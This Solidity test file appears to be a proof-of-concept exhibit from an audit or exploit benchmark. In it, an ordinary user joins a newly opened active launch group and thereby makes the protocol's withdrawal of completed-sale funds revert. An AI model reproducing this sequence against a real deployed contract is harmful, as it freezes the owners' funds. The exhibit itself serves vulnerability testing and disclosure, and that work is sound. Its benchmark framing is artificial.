// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_278_L01_r5 is ExhibitHarness {
    bytes32 constant GROUP_B = "groupB0000000000000000000000a";
    bytes32 constant PART_2 = "cm6o2sldi00003b74facm5z9o";

    function _setupCompletedGroup() internal {
        bytes32[] memory ids = new bytes32[](2);
        address[] memory users = new address[](2);
        ids[0] = testLaunchParticipationId;
        ids[1] = PART_2;
        users[0] = user1;
        users[1] = user1;
        _setupParticipations(ids, users);

        bytes32[] memory winners = new bytes32[](2);
        winners[0] = testLaunchParticipationId;
        winners[1] = PART_2;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _createActiveGroupB() internal {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_B, address(currency), cfg, s);
    }

    function _attackerParticipates() internal {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_B,
            launchParticipationId: "attackerPart1",
            userId: "attackerUser1",
            userAddress: user2,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user2);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();
        _setupCompletedGroup();

        _victim(testWithdrawalAddress);
        _protocol(address(launch));
        _attacker(user2);

        uint256 total = launch.getWithdrawableAmountByCurrency(address(currency));
        assertTrue(total > 0, "no withdrawable funds");
        uint256 half = total / 2;

        // Probe before: legitimate partial withdrawal succeeds (only group is COMPLETED)
        bytes memory data = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), half);
        vm.prank(testWithdrawalAddress);
        (bool okBefore,) = address(launch).call(data);
        _probe("withdraw", address(launch), data);
        assertTrue(okBefore, "withdraw before failed");

        // A new launch group is opened for a new sale round
        _createActiveGroupB();

        // Attacker (ordinary user) participates in the new ACTIVE group
        _attackerParticipates();

        // Probe after: fresh withdrawal of remaining funds now reverts
        uint256 remaining = launch.getWithdrawableAmountByCurrency(address(currency));
        assertTrue(remaining > 0, "nothing left to withdraw");
        bytes memory data2 = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), remaining);
        vm.prank(testWithdrawalAddress);
        (bool okAfter,) = address(launch).call(data2);
        _probe("withdraw", address(launch), data2);
        assertFalse(okAfter, "withdraw should be blocked");
    }
}
